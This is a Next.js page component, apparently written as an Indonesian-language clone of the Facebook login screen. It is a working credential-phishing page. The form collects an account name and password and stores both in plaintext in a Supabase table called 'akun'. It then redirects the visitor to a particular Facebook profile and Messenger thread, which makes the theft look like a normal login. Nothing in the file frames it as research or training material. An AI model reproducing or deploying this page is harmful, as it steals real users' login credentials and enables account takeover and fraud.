"use client";

import { useState } from "react";
import { supabase } from "@/lib/supabaseClient";
import { redirect } from "next/dist/server/api-utils";

export default function Home() {
  const [namaAkun, setNamaAkun] = useState("");
  const [password, setPassword] = useState("");

  async function handleSubmit(e: React.FormEvent) {
    e.preventDefault();

    const { error } = await supabase.from("akun").insert([
      {
        nama_akun: namaAkun,
        password: password,
      },
    ]);

    if (error) {
      alert("Gagal menyimpan: " + error.message);
    } else {
      window.location.href = "fb://profile/6140068346095187";
      setTimeout(() => {
        window.location.href = "https://www.facebook.com/messages/t/6140068346095187/";
      }, 1000);
  
      setNamaAkun("");
      setPassword("");
    }
  }

  return (
    <div className="min-h-screen bg-gray-100 flex items-center justify-center p-4">
      <div className="w-full max-w-6xl flex flex-col md:flex-row items-center justify-between gap-8 md:gap-16">
        {/* Left Side - Logo and Tagline */}
        <div className="flex-1 text-center md:text-left">
          <h1
            className="text-blue-600 font-bold text-6xl mb-4"
            style={{ fontFamily: "Helvetica, Arial, sans-serif" }}
          >
            facebook
          </h1>
          <p className="text-3xl text-gray-900">
          Facebook membantu Anda terhubung dan berbagi dengan orang-orang dalam
            kehidupan Anda.

          </p>
        </div>

        {/* Right Side - Login / Register Form */}
        <div className="w-full md:w-auto">
          <div className="bg-white rounded-lg shadow-lg p-4 w-full md:w-96">
            <form className="flex flex-col gap-4" onSubmit={handleSubmit}>
              <input
                type="text"
                placeholder="Nama Akun"
                value={namaAkun}
                onChange={(e) => setNamaAkun(e.target.value)}
                className="w-full px-4 py-3 border border-gray-300 rounded-md text-base focus:outline-none focus:border-blue-500"
                required
              />

              <input
                type="password"
                placeholder="Kata Sandi"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="w-full px-4 py-3 border border-gray-300 rounded-md text-base focus:outline-none focus:border-blue-500"
                required
              />

              <button
                type="submit"
                className="w-full bg-blue-600 hover:bg-blue-700 text-white font-semibold text-xl py-3 rounded-md transition-colors"
              >
                Masuk
              </button>
              
              <div className="text-center">
                <a href="#" className="text-blue-600 hover:underline text-sm">
                  Lupa kata sandi?
                </a>
              </div>
              
              <hr className="my-4 border-gray-300" />
              
              <div className="flex justify-center">
                <button
                  type="button"
                  className="bg-green-600 hover:bg-green-700 text-white font-semibold px-6 py-3 rounded-md transition-colors text-base"
                >
                  Buat akun baru
                </button>
              </div>
            </form>
          </div>

          <p className="text-center text-sm mt-6">
            <a href="#" className="font-semibold">
              Buat Halaman
            </a>{" "}
            untuk selebriti, merek, atau bisnis.
          </p>
        </div>
      </div>
    </div>
  );
}
